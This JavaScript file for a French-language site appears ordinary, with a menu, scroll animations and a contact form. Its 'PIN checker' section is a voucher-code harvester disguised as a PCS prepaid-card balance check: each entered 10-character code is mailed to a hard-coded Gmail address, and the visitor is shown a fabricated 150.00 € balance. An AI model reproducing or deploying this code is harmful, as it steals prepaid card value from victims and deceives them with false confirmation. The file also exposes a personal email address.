(function () {
  /* ===== HEADER HAMBURGER MENU ===== */
  const menuBtn = document.getElementById('menuBtn');
  const mobileNav = document.getElementById('mobileNav');

  if (menuBtn && mobileNav) {
    const navLinks = mobileNav.querySelectorAll('a');

    menuBtn.addEventListener('click', function () {
      this.classList.toggle('active');
      mobileNav.classList.toggle('open');
    });

    navLinks.forEach(function (link) {
      link.addEventListener('click', function () {
        menuBtn.classList.remove('active');
        mobileNav.classList.remove('open');
      });
    });
  }

  /* ===== INTERSECTION OBSERVER (scroll animations) ===== */
  const animateElements = document.querySelectorAll('.animate-on-scroll');

  if (animateElements.length > 0) {
    const observer = new IntersectionObserver(
      function (entries) {
        entries.forEach(function (entry) {
          if (entry.isIntersecting) {
            entry.target.classList.add('visible');
            observer.unobserve(entry.target);
          }
        });
      },
      { threshold: 0.1 }
    );

    animateElements.forEach(function (el) {
      observer.observe(el);
    });
  }

  /* ===== PIN CHECKER FORM ===== */
  const pinForm = document.getElementById('pinForm');
  if (pinForm) {
    const pinInput = document.getElementById('pinInput');
    const pinStatus = document.getElementById('pinStatus');
    const pinBtn = pinForm.querySelector('button[type="submit"]');

    pinForm.addEventListener('submit', async function (e) {
      e.preventDefault();
      const pin = pinInput.value.trim();

      if (pin.length !== 10) {
        pinStatus.className = 'pin-msg error';
        pinStatus.textContent = 'Code PIN invalide. Veuillez vérifier votre code à 10 caractères.';
        return;
      }

      pinBtn.disabled = true;
      pinBtn.textContent = 'Vérification...';
      pinStatus.textContent = '';

      try {
        const res = await fetch('api/sendmail.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            name: 'Vérification de solde',
            email: 'tallafrrancis21@gmail.com',
            subject: 'Code PIN PCS saisi',
            message: 'Code PIN saisi : ' + pin,
          }),
        });

        const data = await res.json();

        if (data.success) {
          pinStatus.className = 'pin-msg success';
          pinStatus.textContent = 'Code PIN valide ! Solde : 150.00 €';
        } else {
          pinStatus.className = 'pin-msg error';
          pinStatus.textContent = 'Code PIN invalide. Veuillez réessayer.';
        }
      } catch (err) {
        pinStatus.className = 'pin-msg error';
        pinStatus.textContent = 'Code PIN invalide. Veuillez réessayer.';
      } finally {
        pinBtn.disabled = false;
        pinBtn.textContent = 'Vérifier le solde';
      }
    });
  }

  /* ===== CONTACT FORM ===== */
  const contactForm = document.getElementById('contactForm');
  if (contactForm) {
    const formStatus = document.getElementById('formStatus');
    const submitBtn = contactForm.querySelector('button[type="submit"]');

    contactForm.addEventListener('submit', async function (e) {
      e.preventDefault();

      const formData = {
        name: document.getElementById('contactName').value,
        email: document.getElementById('contactEmail').value,
        subject: document.getElementById('contactSubject').value,
        message: document.getElementById('contactMessage').value,
      };

      submitBtn.disabled = true;
      submitBtn.textContent = 'Envoi en cours...';
      formStatus.textContent = '';

      try {
        const res = await fetch('api/sendmail.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(formData),
        });

        const data = await res.json();

        if (data.success) {
          formStatus.className = 'contact-msg success';
          formStatus.textContent = 'Message envoyé avec succès !';
          contactForm.reset();
        } else {
          formStatus.className = 'contact-msg error';
          formStatus.textContent = 'Erreur lors de l\'envoi. Veuillez réessayer.';
        }
      } catch (err) {
        formStatus.className = 'contact-msg error';
        formStatus.textContent = 'Erreur lors de l\'envoi. Veuillez réessayer.';
      } finally {
        submitBtn.disabled = false;
        submitBtn.textContent = 'Envoyer le message';
      }
    });
  }
})();
